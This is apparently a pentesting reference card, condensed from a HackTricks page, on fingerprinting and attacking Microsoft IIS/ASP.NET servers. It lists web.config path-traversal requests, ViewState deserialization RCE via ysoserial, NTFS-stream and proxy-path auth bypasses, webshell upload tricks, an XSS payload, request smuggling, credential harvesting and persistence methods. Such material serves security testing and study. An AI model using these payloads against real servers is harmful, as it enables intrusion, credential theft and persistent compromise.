# IIS / ASP.NET Internet Information Services

`network-services-pentesting/pentesting-web/iis-internet-information-services.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/iis-internet-information-services.md)

> Fingerprint and attack Microsoft IIS / ASP.NET hosts: config/source disclosure, web.config/machineKey loot, ViewState RCE, shortname enumeration, auth bypasses, upload-to-RCE, and proxy path-normalisation confusion.

## Fire when you see (fingerprints)
- Response header `Server: Microsoft-IIS/<version>` and `X-Powered-By: ASP.NET`
- `X-FEServer:` / `X-AspNet-Version` headers; `X-FEServer: NHEXCHANGE2016`-style Exchange banners
- Extensions .asp .aspx .ashx .asmx .axd served; URLs with aspnet_client, _vti_bin
- ASPXAUTH / .ASPXAUTH auth cookie; __VIEWSTATE / __VIEWSTATEGENERATOR / __EVENTVALIDATION hidden form fields
- HTTPAPI 2.0 404 error page (Host header mismatch); 'IIS Windows Server' intitle
- Cookieless session path segments like /(S(X))/ accepted
- WWW-Authenticate: NTLM / Negotiate; Basic auth realm on /admin
- Telerik.Web.UI.WebResource.axd reachable; trace.axd / elmah.axd present


## Detection
- Passive: Shodan/Google dorks ssl:"target" http.title:"IIS", site:target ext:aspx|ext:ashx|ext:asmx, inurl:aspnet_client, inurl:_vti_bin
- Read headers directly: nc -v target 80 / openssl s_client -connect target:443 / httpx -l targets.txt -td | grep IIS
- HTTPAPI 2.0 404 => Host header not recognised; inspect TLS cert SAN for real vhost, then vhost brute-force (ffuf -H 'Host: FUZZ.target.com')
- Shortname (tilde ~) scan: IIS-ShortName-Scanner (java -jar iis_shortname_scanner.jar 2 20 URL), shortscan, metasploit scanner/http/iis_shortname_scanner
- trace.axd enabled => detailed per-request logs (IPs, session IDs, cookies, paths, creds)
- badsecrets --url .../login.aspx to test for public/known machineKey; decode ViewState


## Exploitation
- Writable C:\inetpub\wwwroot (icacls shows (F)) => drop cmd.aspx webshell, run as app pool identity (often SeImpersonatePrivilege) then Potato LPE to SYSTEM
- Upload a .config/web.config into a served dir for code execution (payload inside HTML comment)
- Path traversal to leak source: fetch web.config/Views/web.config/connectionstrings.config/global.asax, read assemblyIdentity tags, download /bin/*.dll, decompile with dnSpy/dotPeek to recover routes, creds, API keys, machineKey
- Cookieless-session /bin DLL disclosure: GET /(S(X))/b/(S(X))in/Newtonsoft.Json.dll bypasses direct /bin denial
- machineKey loot (validationKey+decryptionKey) => forge __VIEWSTATE RCE (ysoserial.exe -p ViewState -g TextFormattingRunProperties), decrypt/forge .ASPXAUTH, pivot across farm nodes reusing same keys
- ASPXAUTH default-key impersonation: create user with victim's email on a sibling site using same platform/default keys, replay cookie
- Upload bypass: if only .asp/.aspx blocked, use .cer/.hxt/.htm (stored XSS), SSI .stm/.shtml, trailing-dot shell.aspx. ; arbitrary .cshtml write into MVC view search path renders via view engine despite request-filtering block
- Telerik WebResource.axd unsafe reflection (CVE-2025-3600): type=iec&dkey=1&prtype => pre-auth DoS, RCE on insecure AssemblyResolve
- CVE-2022-30209 auth bypass: password hash collision with cached key logs in as that user
- Post-exploitation: ApplicationHost.config + appcmd list apppool/vdir /text:password harvest decrypted creds; C:\inetpub\history CFGHISTORY snapshots keep old secrets


## Escalation
- Config/source disclosure -> recover machineKey -> ViewState deserialization RCE as worker -> Potato LPE to SYSTEM
- Shortname fragment (SITEBA~1.ZIP) -> GitHub/BigQuery filename recovery -> ffuf suffix brute -> reach web.config/backup -> chain with file-read bug
- machineKey from one node -> lateral across IIS farm reusing static keys (MS found >3000 exposed keys in 2025)
- HTTP/2 downgrade tunnelling / reverse-proxy ..%2f normalisation -> bypass edge path ACLs to admin/internal routes
- Fileless persistence (NET-STAR): ASPX reflective .NET loader, cookie-scoped AES-ECB C2, VirtualPathProvider runtime shell


## Bypasses
- Basic auth bypass IIS 7.5: /admin:$i30:$INDEX_ALLOCATION/admin.php or /admin::$INDEX_ALLOCATION/admin.php
- Trailing-dot upload normalisation: shell.aspx. / shell.aspx.. / shell.aspx...
- Reverse-proxy/IIS path confusion: /anything/..%2fadmin/ (proxy sees /anything/, IIS decodes %2f and serves /admin/)
- HTTP Parameter Pollution WAF bypass: ?param=<svg/¶m=onload=alert(1)> (ASP.NET comma-joins duplicate params)
- .cshtml request-filtering block does not stop MVC view engine internal compilation
- HTTP/2 downgrade smuggling: 'Transfer-Encoding : chunked' (space before colon) ignored by edge, honoured by IIS


## Payloads
```
GET /download_page?id=..%2f..%2fweb.config HTTP/1.1
GET /(S(X))/b/(S(X))in/WebApplication1.dll
/admin::$INDEX_ALLOCATION/admin.php
shell.aspx.
/anything/..%2fadmin/
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "whoami" --path="/app/login.aspx" --apppath="/" --validationalg="SHA1" --validationkey="<K>" --decryptionalg="AES" --decryptionkey="<K>"
Telerik.Web.UI.WebResource.axd?type=iec with dkey=1&prtype=<class>
?param=<svg/¶m=onload=alert(1)>
curl -su 'orange:ZeeiJT' http://<iis>/protected/ (CVE-2022-30209 hash collision)
```


## Tools
- IIS-ShortName-Scanner
- shortscan
- metasploit scanner/http/iis_shortname_scanner
- ffuf
- httpx
- badsecrets
- ysoserial.exe
- dnSpy / dotPeek
- aspnet_regiis.exe
- appcmd.exe
- GodPotato / SigmaPotato
- brainstorm fuzzer_shortname.py (LLM shortname guessing)
- gixy (n/a here)
- the-single-packet-shovel


## Notes
- IIS is case-insensitive; normalise custom wordlists (tr upper->lower | sort -u)
- IIS-specific fuzz targets: /web.config(.bak/.old/.txt), /global.asax, /trace.axd, /elmah.axd, /connectionstrings.config, /appsettings*.json, /secrets.json, /_vti_pvt/service.cnf
- Shortname technique limited to first 6 chars of name + first 3 of extension
- HTTP.sys HTTPS header-line fragmentation (CVE-2026-47291) kernel pool overflow needs MaxRequestBytes>=262144 and tens of thousands of tiny TLS-record header lines
- ASP.NET Core Data Protection key rings under %PROGRAMDATA%\Microsoft\ASP.NET\DataProtection-Keys enable offline secret decryption
- machineKey forgery is not a general copy-paste: ticket format/algos/compat mode must match target


## Diagrams to review (not in text)
- `../../images/image (844).png` — Screenshot of IIS-ShortName-Scanner output showing recovered 8.3 short names; open to see the exact fragment format (e.g. SITEBA~1.ZIP) the tool returns
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (844).png


## Related
- pentesting-web/deserialization/exploiting-__viewstate-parameter
- pentesting-web/deserialization/exploiting-__viewstate-knowing-the-secret
- pentesting-web/file-inclusion
- pentesting-web/file-upload
- pentesting-web/403-and-401-bypasses
- pentesting-web/http-request-smuggling/request-smuggling-in-http-2-downgrades
- pentesting-web/parameter-pollution
- network-services-pentesting/pentesting-web/microsoft-sharepoint
- telerik-ui-aspnet-ajax-unsafe-reflection-webresource-axd



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Internal IP address disclosure technique: the raw page's distinct unauth method — remove the Host header and send `GET / HTTP/1.0` to a redirecting IIS host so a misconfigured 302 leaks an internal IP in the `Location:` header (e.g. Location: https://192.168.5.237/owa/), plus the X-FEServer Exchange banner tell. The card lists X-FEServer only as a fingerprint and never describes this actionable info-disclosure probe. Card should add a Detection/Exploitation bullet: Host-header-stripped HTTP/1.0 request -> internal IP in Location.
- IIS module/handler enumeration + malicious-module persistence: raw '## Enumerating IIS modules and handlers' (appcmd list config /section:system.webServer/globalModules, modules, handlers; custom bin\*.dll; GAC-parked assemblies referenced from IIS; modules quieter than ASPX webshell, trigger on specific cookie/URL/header/UA). Card only has `appcmd list apppool ... password` for cred harvest; the module/handler census + stealth-persistence hunting surface is absent.
